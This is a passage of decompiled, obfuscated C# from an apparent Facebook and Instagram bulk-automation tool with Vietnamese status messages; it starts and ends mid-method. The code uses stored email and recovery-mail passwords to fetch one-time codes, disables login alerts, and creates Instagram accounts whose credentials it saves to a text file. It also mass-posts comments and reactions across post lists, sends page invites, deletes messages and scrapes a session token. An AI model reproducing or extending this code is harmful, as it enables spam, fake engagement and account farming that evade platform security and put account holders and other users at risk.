			GClass6.smethod_56(A38E0E8E, null, "Unlock 956");
			break;
		}
		A38E0E8E.method_49();
		a00DA00E.method_31();
		return result;
	}

	private string method_53(A00DA00E F083D8B3, int EB191E0E, int FE0C5BAA, int int_3 = 60, string string_2 = "")
	{
		if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbGetOtpHotmailChrome"))
		{
			return "fail";
		}
		string text = method_132(EB191E0E, "cUid").ToLower();
		string text2 = method_132(EB191E0E, "cEmail").ToLower();
		string text3 = method_132(EB191E0E, "cPassMail");
		string text4 = method_132(EB191E0E, "cMailRecovery");
		string DEA = method_132(EB191E0E, "cPassMailRecovery");
		string C192E = text3;
		string BC23BA = text4;
		string text5 = F083D8B3.method_109(text2, ref C192E, ref BC23BA, ref DEA);
		if (BC23BA != "" && BC23BA != text4)
		{
			text4 = BC23BA;
			A5325FBA(EB191E0E, "cMailRecovery", text4, "mailrecovery");
			A5325FBA(EB191E0E, "cPassMailRecovery", DEA, "passmailrecovery");
		}
		if (C192E != text3)
		{
			text3 = C192E;
			A5325FBA(EB191E0E, "cPassMail", text3, "passmail");
		}
		if (text5 == "" || text5 == "fail")
		{
			return "fail";
		}
		string text6 = F70BFBB6.GetOtpHotmailByCookie(FE0C5BAA, text2, text5, int_3, text, string_2);
		if (text6 == "")
		{
			text6 = string_2;
		}
		return text6;
	}

	private int DDBA9D15(int int_3, string B01F65AE, A00DA00E F50F8D8A, GClass8 A8801506, string AC0D29A6)
	{
		int result = 0;
		int num = E638E032.random_0.Next(A8801506.method_4("nudSoLuongFrom"), A8801506.method_4("nudSoLuongTo") + 1);
		try
		{
			F50F8D8A.method_14("https://m.facebook.com/messages/");
			F50F8D8A.method_40(1.0);
			for (int i = 0; i < num; i++)
			{
				if (!F50F8D8A.method_28("[id*=threadlist_row_other_user_fbid]", 5.0))
				{
					continue;
				}
				F50F8D8A.F51C9FAA("[id*=threadlist_row_other_user_fbid]");
				F50F8D8A.method_40(1.0);
				if (F50F8D8A.method_28("[data-sigil=\"select-button select-link touchable\"]", 5.0))
				{
					string string_ = F50F8D8A.method_16("return document.querySelector('[value*=\"mm_action=delete\"]').getAttribute('value')").ToString();
					F50F8D8A.method_43("[data-sigil=\"select-button select-link touchable\"]", string_);
					F50F8D8A.method_40(1.0);
					if (F50F8D8A.method_28("[href*=\"/messages/action/?mm_action=delete\"]", 5.0))
					{
						F50F8D8A.F51C9FAA("[href*=\"/messages/action/?mm_action=delete\"]");
						F50F8D8A.method_40(E638E032.random_0.Next(A8801506.method_4("nudDelayFrom"), A8801506.method_4("nudDelayTo") + 1));
					}
				}
			}
		}
		catch
		{
		}
		return result;
	}

	private void method_54(A00DA00E a00DA00E_0)
	{
		try
		{
			a00DA00E_0.method_14("https://m.facebook.com/settings/how_people_find_and_contact_you/");
			a00DA00E_0.method_40(1.0);
			if (a00DA00E_0.method_28("[data-store*=\"8787365733\"]", 15.0))
			{
				a00DA00E_0.F51C9FAA("[data-store*=\"8787365733\"]");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[name=\"privacyx\"]", 15.0))
				{
					a00DA00E_0.E4A9D981("[name=\"privacyx\"]");
					a00DA00E_0.method_40(3.0);
				}
			}
		}
		catch
		{
		}
	}

	private void F700D483(A00DA00E AC2264A3)
	{
		try
		{
			int num;
			do
			{
				AC2264A3.EC39B39B("PrivateInfo");
				num = AC2264A3.method_122();
			}
			while (num == 1);
		}
		catch
		{
		}
	}

	private void method_55(A00DA00E a00DA00E_0)
	{
		try
		{
			a00DA00E_0.method_14("https://m.facebook.com/settings/how_people_find_and_contact_you/");
			a00DA00E_0.method_40(1.0);
			if (a00DA00E_0.method_28("[data-store*=\"8787540733\"]", 20.0))
			{
				a00DA00E_0.F51C9FAA("[data-store*=\"8787540733\"]");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[name=\"privacyx\"]", 15.0))
				{
					a00DA00E_0.E4A9D981("[name=\"privacyx\"]");
					a00DA00E_0.method_40(3.0);
				}
			}
			a00DA00E_0.method_14("https://m.facebook.com/settings/framework/msite/posts/?entry_point=unknown");
			a00DA00E_0.method_40(1.0);
			if (a00DA00E_0.method_28("#root [role=\"button\"]", 15.0))
			{
				a00DA00E_0.F51C9FAA("#root [role=\"button\"]");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[name=\"privacyx\"]", 15.0))
				{
					a00DA00E_0.E4A9D981("[name=\"privacyx\"]");
					a00DA00E_0.method_40(3.0);
				}
			}
			a00DA00E_0.method_14("https://m.facebook.com/privacy/touch/timeline_and_tagging");
			a00DA00E_0.method_40(1.0);
			if (a00DA00E_0.method_28("[data-store*=\"10153940308610734\"]", 15.0))
			{
				a00DA00E_0.F51C9FAA("[data-store*=\"10153940308610734\"]");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[data-store*=\"286958161406148\"]", 15.0))
				{
					a00DA00E_0.E4A9D981("[data-store*=\"286958161406148\"]");
					a00DA00E_0.method_40(3.0);
				}
			}
			a00DA00E_0.method_14("https://m.facebook.com/privacy/touch/timeline_and_tagging");
			if (a00DA00E_0.method_28("[data-store*=\"8787530733\"]", 15.0))
			{
				a00DA00E_0.F51C9FAA("[data-store*=\"8787530733\"]");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[value=\"286958161406148\"]", 15.0))
				{
					a00DA00E_0.E4A9D981("[value=\"286958161406148\"]");
					a00DA00E_0.method_40(3.0);
				}
			}
		}
		catch
		{
		}
	}

	private int method_56(int BA8D743A, string string_2, A00DA00E a00DA00E_0, GClass8 DF14D59B, string string_3, string string_4)
	{
		int result = 0;
		try
		{
			a00DA00E_0.method_14("https://m.facebook.com/privacy/touch/timeline_and_tagging");
			a00DA00E_0.method_40(1.0);
			if (a00DA00E_0.method_28("[data-store*=\"8787530733\"]", 15.0))
			{
				a00DA00E_0.E4A9D981("[data-store*=\"8787530733\"]");
				a00DA00E_0.method_40(1.0);
				if (a00DA00E_0.method_28("[data-store*=\"300645083384735\"]", 10.0))
				{
					a00DA00E_0.E4A9D981("[data-store*=\"300645083384735\"]");
					a00DA00E_0.method_40(3.0);
				}
			}
			a00DA00E_0.method_14("https://m.facebook.com/settings/subscribe/");
			a00DA00E_0.method_40(1.0);
			if (a00DA00E_0.method_28("[action*=\"can_comment\"] label", 15.0))
			{
				a00DA00E_0.DC108C3D("[action*=\"can_comment\"] label");
				a00DA00E_0.method_40(1.0);
				a00DA00E_0.E4A9D981("[action*=\"can_comment\"] label");
				a00DA00E_0.DC108C3D("[action*=\"public_profile_media\"] label");
				a00DA00E_0.method_40(1.0);
				a00DA00E_0.E4A9D981("[action*=\"public_profile_media\"] label");
				a00DA00E_0.method_40(3.0);
			}
		}
		catch
		{
		}
		return result;
	}

	private int method_57(ref string string_2, int int_3, string string_3, A00DA00E a00DA00E_0, GClass8 F6BE4088, string string_4, string string_5)
	{
		int result = 0;
		int num = F6BE4088.method_4("typePass");
		F6BE4088.method_5("ckbUpAvatar");
		F6BE4088.method_1("txtPathImage");
		new List<string>();
		new List<string>();
		F6BE4088.method_5("ckbFollow");
		F6BE4088.method_5("ckbBio");
		E638E032.random_0.Next(F6BE4088.method_4("nudSoLuongFrom"), F6BE4088.method_4("nudSoLuongTo") + 1);
		a00DA00E_0.method_48();
		try
		{
			string_2 = "fail";
			string string_6 = "Minsoft_" + GClass6.smethod_44(6);
			if (num == 1)
			{
				string_6 = F6BE4088.method_1("txtPassword");
			}
			a00DA00E_0.method_14("https://www.instagram.com/");
			string text = a00DA00E_0.C122723F(string_6);
			if (Convert.ToBoolean(text.Split('|')[0]))
			{
				string_2 = "success";
				string text2 = text.Substring(text.IndexOf("|") + 1);
				if (text2.Trim('|') != "")
				{
					lock (object_1)
					{
						File.AppendAllText("accountIG.txt", text2 + Environment.NewLine);
					}
				}
			}
			else
			{
				a00DA00E_0.method_14("https://m.facebook.com/home.php");
			}
		}
		catch
		{
		}
		a00DA00E_0.method_49();
		return result;
	}

	private int method_58(A00DA00E B33052A8, int int_3)
	{
		int result = 1;
		string f7BF148B = method_132(int_3, "cPassword");
		try
		{
			B33052A8.method_14("https://m.facebook.com/login_alerts/settings/");
			B33052A8.method_41(2, 3);
			for (int i = 0; i < 2; i++)
			{
				if (!B33052A8.method_28("article [data-sigil=\"touchable\"] a", 5.0))
				{
					continue;
				}
				B33052A8.F51C9FAA("article [data-sigil=\"touchable\"] a|" + i);
				B33052A8.method_40(1.0);
				if (B33052A8.method_28("fieldset label:nth-child(1) [checked=\"1\"]", 5.0))
				{
					B33052A8.F51C9FAA("fieldset label:nth-child(1)");
					B33052A8.method_40(1.0);
					B33052A8.F51C9FAA("[type=\"submit\"]");
					B33052A8.method_40(1.0);
					if (B33052A8.method_28("[type=\"password\"]", 5.0))
					{
						B33052A8.D4AB1315("[type=\"password\"]", f7BF148B);
						B33052A8.method_41(2, 3);
						B33052A8.F51C9FAA("[type=\"submit\"]");
						B33052A8.method_41(2, 3);
					}
				}
			}
		}
		catch
		{
		}
		return result;
	}

	private int method_59(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3)
	{
		int result = 1;
		List<string> list = gclass8_0.method_3("txtTenPhu");
		try
		{
			a00DA00E_0.method_14("https://m.facebook.com/profile/edit/info/nicknames");
			a00DA00E_0.method_41(2, 3);
			if (a00DA00E_0.method_28("[name=\"text\"]", 10.0))
			{
				a00DA00E_0.D4AB1315("[name=\"text\"]", list[E638E032.random_0.Next(0, list.Count)]);
				a00DA00E_0.method_40(1.0);
				a00DA00E_0.F51C9FAA("[data-sigil=\"profile-card edit-info-card\"] [data-sigil=\"touchable\"]");
				a00DA00E_0.method_40(1.0);
				a00DA00E_0.F51C9FAA("[type=\"submit\"]");
			}
		}
		catch
		{
			result = 1;
			return 1;
		}
		return result;
	}

	private int method_60(int int_3, string string_2, A00DA00E FC103499, GClass8 EC8ECA1A, string string_3)
	{
		int result = 0;
		int num = E638E032.random_0.Next(EC8ECA1A.method_4("nudSoLuongFrom"), EC8ECA1A.method_4("nudSoLuongTo") + 1);
		int b = EC8ECA1A.method_4("nudDelayFrom");
		int num2 = EC8ECA1A.method_4("nudDelayTo");
		List<string> list = EC8ECA1A.method_3("txtTuKhoa");
		int num3 = 0;
		string text = "";
		try
		{
			FC103499.method_14("https://m.facebook.com/profile/intro/edit/public/");
			FC103499.method_41(2, 3);
			if (FC103499.method_28("[data-sigil=\"context-layer-root content-pane\"]", 10.0))
			{
				FC103499.method_20("[role=\"main\"] [role=\"button\"]|" + 6);
				FC103499.F51C9FAA("[role=\"main\"] [role=\"button\"]|" + 6);
				FC103499.method_40(1.0);
				string text2 = FC103499.D817272A(10.0, new List<string> { "[data-sigil=\"content-pane\"]>div>div>div>div:nth-child(2)>div:nth-child(3) [data-visualcompletion=\"css-img\"]", "[type=\"text\"]" });
				if (text2 == "[data-sigil=\"content-pane\"]>div>div>div>div:nth-child(2)>div:nth-child(3) [data-visualcompletion=\"css-img\"]")
				{
					FC103499.F51C9FAA("[data-sigil=\"content-pane\"]>div>div>div>div:nth-child(2)>div:nth-child(3) [data-visualcompletion=\"css-img\"]");
					FC103499.method_40(1.0);
				}
				else if (text2 == "[type=\"text\"]")
				{
					for (int i = 2; i < num3; i++)
					{
						FC103499.F51C9FAA("[data-visualcompletion=\"css-img\"]|" + i);
						FC103499.method_40(1.0);
					}
				}
				if (text2 != "")
				{
					for (int j = 0; j < num; j++)
					{
						text = list[E638E032.random_0.Next(0, list.Count)];
						list.Remove(text);
						FC103499.D4AB1315("[type=\"text\"]", text);
						FC103499.method_41(3, 5);
						num3 = Convert.ToInt32(FC103499.method_16("return document.querySelectorAll('[data-sigil=\"content-pane\"] div:nth-child(2)>div:nth-child(2)>div>div').length").ToString());
						if (num3 > 0)
						{
							FC103499.F51C9FAA("[data-sigil=\"content-pane\"] div:nth-child(2)>div:nth-child(2)>div>div|" + E638E032.random_0.Next(0, num3));
							FC103499.method_41(b, num2 + 1);
						}
					}
					FC103499.F51C9FAA("[data-sigil=\"content-pane\"] [role=\"button\"]|" + 1);
				}
			}
		}
		catch
		{
			result = 1;
			return 1;
		}
		return result;
	}

	public bool C294EA80(A00DA00E a00DA00E_0, string E23F5B96, string string_2)
	{
		bool result = true;
		try
		{
			string text = E23F5B96 + "\\" + string_2;
			if (Directory.Exists(text) && File.Exists(text + "\\noidung.txt"))
			{
				return true;
			}
			result = false;
			GClass6.smethod_28(text);
			string json = a00DA00E_0.D8883116(string_2);
			JObject jObject = JObject.Parse(json);
			string text2 = jObject["content"]!.ToString();
			if (text2 != "")
			{
				result = true;
				string path = text + "\\noidung.txt";
				File.WriteAllText(path, text2);
			}
			List<string> list = new List<string>();
			JArray jArray = JArray.Parse(jObject["image"]!.ToString());
			for (int i = 0; i < jArray.Count; i++)
			{
				list.Add(jArray[i].ToString());
			}
			if (list.Count > 0)
			{
				result = true;
				string text3 = text + "\\image";
				GClass6.smethod_28(text3);
				for (int j = 0; j < list.Count; j++)
				{
					ADBF772A.AB0FB510(list[j], text3, j.ToString());
				}
			}
		}
		catch
		{
		}
		return result;
	}

	public string AAB9CE01(A00DA00E a00DA00E_0, string A6349483)
	{
		string result = "";
		try
		{
			string text = a00DA00E_0.method_36();
			string string_ = "https://m.facebook.com/" + text + "/posts/pcb." + A6349483;
			string input = a00DA00E_0.method_46(string_);
			result = Regex.Match(input, "playable_url_hd:\"(.*?)\"").Groups[1].Value;
		}
		catch
		{
		}
		return result;
	}

	private int method_61(int A2065F2B, string E79BE711, A00DA00E a00DA00E_0, int int_3, int E8B271B9, int FB94DA29, int int_4, string string_2)
	{
		int num = 0;
		bool flag = false;
		int num2 = E638E032.random_0.Next(int_3, E8B271B9 + 1);
		try
		{
			while (true)
			{
				IL_01d7:
				if (!flag)
				{
					a00DA00E_0.method_14("https://m.facebook.com/pages/launchpoint/liked_pages/?ref=bookmarks&from=pages_nav_home");
				}
				else
				{
					a00DA00E_0.method_14("https://www.facebook.com/pages/?category=liked&ref=bookmarks");
				}
				a00DA00E_0.method_40(2.0);
				int num3 = a00DA00E_0.method_122();
				if (num3 == 1)
				{
					continue;
				}
				if (!new List<int> { -3, -2, -1, 2 }.Contains(num3))
				{
					switch (a00DA00E_0.C3250D05())
					{
					case 1:
					{
						if (!flag)
						{
							flag = true;
							a00DA00E_0.method_48();
							a00DA00E_0.B33FF529();
							continue;
						}
						a00DA00E_0.method_54();
						string text = "[aria-label=\"Following\"]";
						while (!a00DA00E_0.method_3() && !a00DA00E_0.method_4())
						{
							if (num % 5 == 1)
							{
								num3 = a00DA00E_0.method_122();
								if (num3 == 1)
								{
									goto IL_01d7;
								}
								if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
								{
									return -1;
								}
							}
							if (!a00DA00E_0.method_28(text))
							{
								a00DA00E_0.F49F5326();
								if (!a00DA00E_0.method_28(text))
								{
									break;
								}
							}
							a00DA00E_0.method_19(text);
							a00DA00E_0.method_40(1.0);
							num++;
							if (num < num2)
							{
								D6AECB1B(A2065F2B, E79BE711 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num}/{num2}), đơ\u0323i {{time}}s...", FB94DA29, int_4);
								continue;
							}
							break;
						}
						break;
					}
					case 2:
					{
						if (!a00DA00E_0.method_28("[data-sigil*=\"flyout-action-trigger\"]", 10.0))
						{
							break;
						}
						for (int i = 0; i < num2; i++)
						{
							a00DA00E_0.method_20("[data-sigil*=\"flyout-action-trigger\"]|" + i);
							if (!a00DA00E_0.F51C9FAA("[data-sigil*=\"flyout-action-trigger\"]|" + i))
							{
								break;
							}
							if (a00DA00E_0.method_28("[data-ajaxify-href*=\"/a/profile.php?unfan\"]", 15.0))
							{
								a00DA00E_0.F51C9FAA("[data-ajaxify-href*=\"/a/profile.php?unfan\"]|" + i);
								a00DA00E_0.method_40(1.0);
								num++;
								if (num >= num2)
								{
									break;
								}
								a00DA00E_0.F51C9FAA("[data-sigil*=\"flyout-action-trigger\"]|" + i);
								D6AECB1B(A2065F2B, E79BE711 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num}/{num2}), đơ\u0323i {{time}}s...", FB94DA29, int_4);
							}
						}
						break;
					}
					}
					break;
				}
				return -1;
			}
		}
		catch (Exception)
		{
		}
		if (flag)
		{
			a00DA00E_0.method_49();
		}
		return num;
	}

	public int FBA37B01(int int_3, string C4AD113D, A00DA00E FC9767BB, GClass8 gclass8_0, string string_2 = "", string E2B26C86 = "")
	{
		int fCAC748E = gclass8_0.method_4("nudTimeFrom");
		int e29F = gclass8_0.method_4("nudTimeTo");
		int fCAC748E2 = gclass8_0.method_4("nudDelayFrom");
		int e29F2 = gclass8_0.method_4("nudDelayTo");
		int minValue = gclass8_0.method_4("nudSoLuongUidFrom");
		int num = gclass8_0.method_4("nudSoLuongUidTo");
		bool flag = gclass8_0.method_5("ckbInteract");
		string text = gclass8_0.method_1("typeReaction", "Like");
		bool flag2 = gclass8_0.method_5("ckbComment");
		bool flag3 = gclass8_0.method_5("ckbSendAnh");
		string path = gclass8_0.method_1("txtAnh");
		bool flag4 = gclass8_0.method_5("ckbAutoDeleteComment");
		bool flag5 = gclass8_0.method_5("ckbTuDongXoaUid");
		bool flag6 = gclass8_0.method_5("ckbUuTienMbasic");
		List<string> list = gclass8_0.method_3("txtIdPost");
		int num2 = 0;
		bool flag7 = false;
		try
		{
			List<string> list2 = new List<string>();
			List<string> bC0244B = new List<string>();
			List<string> list3 = new List<string>();
			if (flag3)
			{
				bC0244B = Directory.GetFiles(path).ToList();
				list3 = EAB8FD20(bC0244B);
			}
			int num3 = E638E032.random_0.Next(minValue, num + 1);
			if (num3 > list.Count)
			{
				num3 = list.Count;
			}
			list = AF9ED70D.smethod_0(list);
			int num4 = 0;
			while (num4 < num3)
			{
				string text2 = "";
				string text3 = "";
				if (flag5)
				{
					lock (dictionary_13)
					{
						if (dictionary_13[E2B26C86].Count == 0)
						{
							break;
						}
						text2 = dictionary_13[E2B26C86][E638E032.random_0.Next(0, dictionary_13[E2B26C86].Count)];
						dictionary_13[E2B26C86].Remove(text2);
						goto IL_01f9;
					}
				}
				text2 = list[num4];
				goto IL_01f9;
				IL_01f9:
				if (GClass6.A634CC94(text2))
				{
					text3 = text2;
					text2 = "https://facebook.com/" + text3;
				}
				else
				{
					if (text2.StartsWith("http"))
					{
						text3 = Regex.Match(text2, "comment_id=(\\d+)").Groups[1].Value;
					}
					if (text3.Contains("_"))
					{
						text3 = text3.Split('_')[1];
					}
				}
				method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Open {text3}...");
				int num6;
				while (true)
				{
					if (!flag6)
					{
						FC9767BB.method_14(text2);
					}
					else
					{
						FC9767BB.method_14("https://mbasic.facebook.com/" + text3);
					}
					int num5 = FC9767BB.method_122();
					if (num5 == 1)
					{
						continue;
					}
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num5))
					{
						num6 = FC9767BB.C3250D05();
						if (num6 == 3 && !flag6)
						{
							string text4 = FC9767BB.method_13();
							text4 = text4.Replace("https://mbasic.facebook.com/", "https://facebook.com/");
							FC9767BB.method_14(text4);
							num6 = 1;
						}
						if (num6 != 1)
						{
							break;
						}
						if (!flag7)
						{
							flag7 = true;
							FC9767BB.method_48();
							if (FC9767BB.B33FF529() == 1)
							{
								continue;
							}
						}
						FC9767BB.method_54();
						break;
					}
					return -1;
				}
				if (!flag)
				{
					text = "";
				}
				string text5 = "";
				string text6 = "";
				if (flag2)
				{
					if (flag4)
					{
						lock (AD959A86)
						{
							if (AD959A86[E2B26C86].Count == 0)
							{
								break;
							}
							int index = E638E032.random_0.Next(0, AD959A86[E2B26C86].Count);
							text5 = AD959A86[E2B26C86][index];
							AD959A86[E2B26C86].RemoveAt(index);
							goto IL_0488;
						}
					}
					if (list2.Count == 0)
					{
						list2 = EAB8FD20(AD959A86[E2B26C86]);
					}
					int index2 = E638E032.random_0.Next(0, list2.Count);
					text5 = list2[index2];
					list2.RemoveAt(index2);
					goto IL_0488;
				}
				goto IL_04a9;
				IL_04a9:
				if (flag3)
				{
					if (list3.Count == 0)
					{
						list3 = EAB8FD20(bC0244B);
					}
					text6 = list3[E638E032.random_0.Next(0, list3.Count)];
					list3.Remove(text6);
				}
				switch (num6)
				{
				case 1:
					D6AECB1B(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Xem bài viết {{time}}s...", fCAC748E, e29F);
					FC9767BB.method_111(text3, text, text5, text6);
					break;
				case 3:
					D6AECB1B(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Xem bài viết {{time}}s...", fCAC748E, e29F);
					FC9767BB.method_110(text3, text, text5, text6);
					break;
				default:
				{
					if (!(FC9767BB.D817272A(5.0, new List<string> { "[data-sigil=\"m-feed-voice-subtitle\"]", "[data-sigil=\"timestamp\"]" }) == "[data-sigil=\"m-feed-voice-subtitle\"]"))
					{
						break;
					}
					if (FC9767BB.method_28("[data-sigil=\"m-video-play-button playInlineVideo\"]"))
					{
						FC9767BB.DC108C3D("document.querySelector('[data-sigil=\"m-video-play-button playInlineVideo\"]')");
						FC9767BB.method_41(2, 3);
						FC9767BB.method_17("[data-sigil=\"m-video-play-button playInlineVideo\"]");
						FC9767BB.method_41(2, 3);
					}
					D6AECB1B(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Xem bài viết {{time}}s...", fCAC748E, e29F);
					if (flag)
					{
						method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Thả cảm xúc...");
						string text7 = "[data-uri*=\"facebook.com/a/comment.php\"][data-uri*=\"reaction_comment_id=" + text3 + "\"]";
						if (FC9767BB.method_28(text7) && FC9767BB.method_16("return JSON.parse(document.querySelector('" + text7 + "').getAttribute('data-store')).reaction").ToString() == "0")
						{
							if (FC9767BB.method_30(text7))
							{
								FC9767BB.method_41(1, 3);
							}
							FC9767BB.F51C9FAA(text7);
						}
						FC9767BB.method_41(2, 3);
					}
					if (!(flag2 || flag3))
					{
						break;
					}
					method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Comment...");
					string text8 = "[data-uri*=\"/comment/replies/\"][data-uri$=\"" + text3 + "\"],[href*=\"/comment/replies/\"][href$=\"" + text3 + "\"]";
					if (FC9767BB.method_28(text8, 5.0))
					{
						if (FC9767BB.method_30(text8))
						{
							FC9767BB.method_41(2, 3);
						}
						FC9767BB.F51C9FAA(text8);
						FC9767BB.method_41(2, 3);
						if (flag3)
						{
							method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Comment Ảnh...");
							FC9767BB.D4AB1315("[action^=\"/a/comment.php?parent_comment_id=" + text3 + "\"] [data-sigil=\"m-raw-file-input\"]", text6);
							int tickCount = Environment.TickCount;
							do
							{
								FC9767BB.method_40(1.0);
							}
							while (Environment.TickCount - tickCount < 30000 && !FC9767BB.method_28("[data-sigil=\"touchable\"]>img"));
							FC9767BB.method_41(2, 3);
						}
						if (flag2)
						{
							method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Comment Text...");
							FC9767BB.method_41(2, 3);
							text8 = FC9767BB.D817272A(0.0, new List<string>
							{
								"[id^=\"comment_replies_inline_composer_input\"][id$=\"" + text3 + "\"]",
								"#composerInput"
							});
							FC9767BB.D4AB1315(text8, text5);
							FC9767BB.method_41(2, 3);
						}
						method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Nhấn Submit...");
						for (int i = 0; i < 10; i++)
						{
							if (FC9767BB.F51C9FAA("[action^=\"/a/comment.php?parent_comment_id\"] [type=\"submit\"],button[data-reply-to=\"" + text3 + "\"]"))
							{
								break;
							}
							GClass6.smethod_47(1.0);
						}
						method_123(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}): Đợi Submit...");
						for (int j = 0; j < 60; j++)
						{
							if (FC9767BB.method_16("return document.querySelector('" + text8 + "').value").ToString() == "")
							{
								break;
							}
							GClass6.smethod_47(1.0);
						}
					}
					FC9767BB.method_41(2, 3);
					break;
				}
				}
				num2++;
				if (num2 < num3)
				{
					D6AECB1B(int_3, C4AD113D + $"Đang {string_2} ({num2 + 1}/{num3}) đợi {{time}}s...", fCAC748E2, e29F2);
					num4++;
					continue;
				}
				break;
				IL_0488:
				text5 = GClass6.C61F4EB9(text5);
				string newValue = GClass7.smethod_1(FC9767BB);
				text5 = text5.Replace("[u]", newValue);
				goto IL_04a9;
			}
		}
		catch
		{
			num2 = -1;
		}
		if (flag7)
		{
			FC9767BB.method_49();
		}
		return num2;
	}

	public int method_62(int int_3, string string_2, A00DA00E A1A4EB22, GClass8 gclass8_0, string E5B1ECAA)
	{
		string text = gclass8_0.method_1("txtIdPage");
		int bA38C = gclass8_0.method_4("nudSoLuongFrom");
		int f6183B = gclass8_0.method_4("nudSoLuongTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		int num = 0;
		int num2 = A1A4EB22.D9AD2D17(bA38C, f6183B);
		bool flag = false;
		try
		{
			while (true)
			{
				IL_01e6:
				if (flag || GClass6.IsUid(text))
				{
					A1A4EB22.method_14("https://facebook.com/" + text);
				}
				else
				{
					A1A4EB22.method_14("https://m.facebook.com/send_page_invite/?pageid=" + text + "&reference=msite_friends_inviter_card");
				}
				int num3 = A1A4EB22.C3250D05();
				if (num3 == 1)
				{
					if (!flag)
					{
						flag = true;
						A1A4EB22.method_48();
						if (A1A4EB22.B33FF529() == 1)
						{
							continue;
						}
					}
					A1A4EB22.method_54();
					string json = A1A4EB22.EC39B39B("MoiBanBeLikePageWWW");
					Convert.ToBoolean(JObject.Parse(json)["success"]);
					break;
				}
				if (A1A4EB22.method_28("#m_invitee_list"))
				{
					while (num < num2)
					{
						int num4 = A1A4EB22.method_122();
						if (num4 != 1)
						{
							if (!new List<int> { -3, -2, -1, 2 }.Contains(num4))
							{
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {E5B1ECAA} ({num + 1}/{num2})...");
								if (!A1A4EB22.method_19("[type=\"submit\"]|" + num))
								{
									num++;
									if (num != num2)
									{
										D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {E5B1ECAA} ({num}/{num2}), đợi {{time}}s...", fCAC748E, e29F);
										continue;
									}
									break;
								}
								break;
							}
							return -1;
						}
						goto IL_01e6;
					}
					break;
				}
				return num;
			}
		}
		catch
		{
		}
		if (flag)
		{
			A1A4EB22.method_49();
		}
		return num;
	}

	public int method_63(int int_3, string string_2, A00DA00E F22B49B9, int F5261A0E, int int_4, int CCB0B1B1, int int_5, int int_6, int int_7, bool bool_6, bool F7B4D71C, string E9807EAD, int BFBA7D1F, int int_8, bool bool_7, bool A336453C, int EA956AB3, int B138811A, bool bool_8, string DF11A624, string string_3, ref int int_9, GClass8 A82B5892)
	{
		int_9 = 2;
		F22B49B9.CEAB710B();
		F22B49B9.B33FF529();
		int num = 0;
		F22B49B9.method_48();
		try
		{
			bool flag = false;
			int num2 = E638E032.random_0.Next(F5261A0E, int_4 + 1);
			int num3 = 0;
			while (true)
			{
				IL_003d:
				List<string> list = new List<string>();
				if (A336453C)
				{
					list = GClass7.smethod_8(F22B49B9, bool_8);
					if (list.Count == 0)
					{
						break;
					}
				}
				while (num < num2)
				{
					if (!F22B49B9.method_3())
					{
						if (num == 0)
						{
							num3++;
							if (num3 == 4)
							{
								break;
							}
						}
						try
						{
							string text = "";
							string string_4 = "[role=\"dialog\"] form[method=\"POST\"] [role=\"textbox\"]";
							bool flag2 = false;
							bool flag3 = true;
							int num4 = 0;
							num4 = 1;
							int num5 = 1;
							int num6 = 1;
							while (true)
							{
								IL_0093:
								F22B49B9.method_14("https://www.facebook.com/");
								F22B49B9.method_41(2, 3);
								text = "[aria-label$=\"imeline\"]~div";
								try
								{
									F22B49B9.EC2DDB08.SwitchTo().Alert().Accept();
								}
								catch (Exception)
								{
								}
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Check popup...");
								if (flag3)
								{
									F22B49B9.method_54();
								}
								int num7 = F22B49B9.method_122();
								if (num7 == 1)
								{
									continue;
								}
								if (!new List<int> { -3, -2, -1, 2 }.Contains(num7))
								{
									method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Tìm vùng nhập bài...");
									for (int i = 1; i < 5; i++)
									{
										if (flag2 = F22B49B9.method_28(text))
										{
											break;
										}
										F22B49B9.E49C4AB9(0, i * 1000);
										F22B49B9.method_40(2.0);
									}
									if (flag3)
									{
										flag3 = false;
										string text2 = F22B49B9.method_16("return require('DTSGInitData').token").ToString();
										string text3 = F22B49B9.method_36();
